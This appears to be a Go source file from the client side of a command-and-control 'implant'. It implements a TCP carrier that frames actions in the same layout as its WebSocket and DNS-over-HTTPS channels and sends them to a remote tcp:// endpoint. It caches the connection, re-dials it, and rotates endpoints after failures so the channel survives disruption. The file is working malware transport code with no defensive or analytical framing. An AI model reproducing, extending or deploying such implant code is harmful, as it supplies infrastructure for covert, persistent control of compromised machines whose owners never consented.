package main

import (
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"
)

const maxTCPCarrierReply = 8 << 20

// buildCarrierActionFrame packs an action frame using the same binary layout
// as the WebSocket and (inside DNS) DoH carriers.
func buildCarrierActionFrame(body []byte, transportID string) []byte {
	if transportID == "" {
		frame := make([]byte, 1+len(body))
		frame[0] = 1
		copy(frame[1:], body)
		return frame
	}
	tid := []byte(transportID)
	frame := make([]byte, 3+len(tid)+len(body))
	frame[0] = 2
	frame[1] = byte(len(tid) >> 8)
	frame[2] = byte(len(tid))
	copy(frame[3:], tid)
	copy(frame[3+len(tid):], body)
	return frame
}

func (c *implantClient) closeTCP() {
	c.tcpMu.Lock()
	defer c.tcpMu.Unlock()
	if c.tcp != nil {
		_ = c.tcp.Close()
		c.tcp = nil
	}
	c.tcpEndpoint = ""
}

func tcpCarrierAddress(rawURL string) (string, error) {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil {
		return "", fmt.Errorf("implant: tcp endpoint parse: %w", err)
	}
	if !strings.EqualFold(u.Scheme, "tcp") || u.Host == "" {
		return "", fmt.Errorf("implant: tcp endpoint must look like tcp://host:port (got %q)", rawURL)
	}
	return u.Host, nil
}

// postTCP carries one action frame over a length-prefixed TCP stream:
//
//	uint32BE(len) + actionFrame
//	uint32BE(len) + replyFrame
//
// A connection is cached across calls and re-dialed after any error.
func (c *implantClient) postTCP(ctx context.Context, ep endpointState, body []byte, transportID string) ([]byte, int, error) {
	addr, err := tcpCarrierAddress(ep.URL)
	if err != nil {
		c.rotateEndpoint()
		return nil, 0, err
	}
	frame := buildCarrierActionFrame(body, transportID)
	c.tcpMu.Lock()
	defer c.tcpMu.Unlock()
	if c.tcp == nil || c.tcpEndpoint != addr {
		if c.tcp != nil {
			_ = c.tcp.Close()
			c.tcp = nil
		}
		dialCtx, cancel := context.WithTimeout(ctx, 15*time.Second)
		dialFn := c.dialContext
		if dialFn == nil {
			dialFn = defaultDialContext
		}
		conn, derr := dialFn(dialCtx, "tcp", addr)
		cancel()
		if derr != nil {
			c.tcpEndpoint = ""
			c.rotateEndpoint()
			return nil, 0, fmt.Errorf("implant: tcp dial %s: %w", addr, derr)
		}
		c.tcp = conn
		c.tcpEndpoint = addr
	}
	deadline := time.Now().Add(20 * time.Second)
	if d, ok := ctx.Deadline(); ok && d.Before(deadline) {
		deadline = d
	}
	_ = c.tcp.SetDeadline(deadline)
	if len(frame) > int(^uint32(0)) {
		return nil, 0, errors.New("implant: tcp frame too large")
	}
	var hdr [4]byte
	binary.BigEndian.PutUint32(hdr[:], uint32(len(frame)))
	if _, err := c.tcp.Write(hdr[:]); err != nil {
		c.resetTCPLocked()
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: tcp write: %w", err)
	}
	if _, err := c.tcp.Write(frame); err != nil {
		c.resetTCPLocked()
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: tcp write: %w", err)
	}
	if _, err := io.ReadFull(c.tcp, hdr[:]); err != nil {
		c.resetTCPLocked()
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: tcp read length: %w", err)
	}
	n := binary.BigEndian.Uint32(hdr[:])
	if n == 0 || n > maxTCPCarrierReply {
		c.resetTCPLocked()
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: tcp reply frame size %d out of range", n)
	}
	reply := make([]byte, n)
	if _, err := io.ReadFull(c.tcp, reply); err != nil {
		c.resetTCPLocked()
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: tcp read reply: %w", err)
	}
	out, status, errMsg, derr := decodeWSGatewayReply(reply)
	if derr != nil {
		c.resetTCPLocked()
		c.rotateEndpoint()
		return nil, 0, fmt.Errorf("implant: tcp reply: %w", derr)
	}
	if status != http.StatusOK {
		// Application-level rejection: drop the socket so the next call
		// re-dials cleanly, but return the status to the caller.
		c.resetTCPLocked()
		return []byte(errMsg), status, nil
	}
	return out, http.StatusOK, nil
}

func (c *implantClient) resetTCPLocked() {
	if c.tcp != nil {
		_ = c.tcp.Close()
		c.tcp = nil
	}
	c.tcpEndpoint = ""
}
